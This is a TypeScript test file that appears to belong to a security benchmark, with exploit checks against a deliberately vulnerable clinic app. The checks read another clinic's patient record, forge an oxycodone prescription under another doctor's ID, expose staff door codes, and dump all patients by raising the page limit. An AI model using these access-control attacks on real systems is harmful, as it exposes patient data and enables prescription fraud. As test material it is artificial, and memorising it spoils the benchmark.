import type { Hole } from '../../support/types.ts';
import { doctor, reception } from './people.ts';

const otherClinic: Hole = {
  id: 'clinic-01',
  async exploit(target) {
    const reader = await doctor(target, 1);
    return (await reader.get('/api/patients/100')).text.includes('record of patient 100');
  },
};

const signedByAnother: Hole = {
  id: 'clinic-03',
  async exploit(target) {
    const author = await doctor(target, 1);
    const { json: staff } = await author.get('/api/staff');
    // Users are numbered in the order they were added: doctor 3 is user 9.
    const order = { patientId: 1, doctorId: 9, drug: 'oxycodone' };
    await author.json('POST', '/api/prescriptions', order);
    const { text } = await (await doctor(target, 3)).get('/api/prescriptions');
    return staff?.length > 0 && text.includes('oxycodone');
  },
};

const doorCodes: Hole = {
  id: 'clinic-07',
  async exploit(target) {
    const reader = await reception(target, 1);
    return /"detail":"D7\d{3}"/.test((await reader.get('/api/staff?show=door_code')).text);
  },
};

const everyPatient: Hole = {
  id: 'clinic-09',
  async exploit(target) {
    const reader = await reception(target, 3);
    return (await reader.get('/api/patients?limit=100000')).json?.length === 200;
  },
};

export const RECORDS: Hole[] = [otherClinic, signedByAnother, doorCodes, everyPatient];
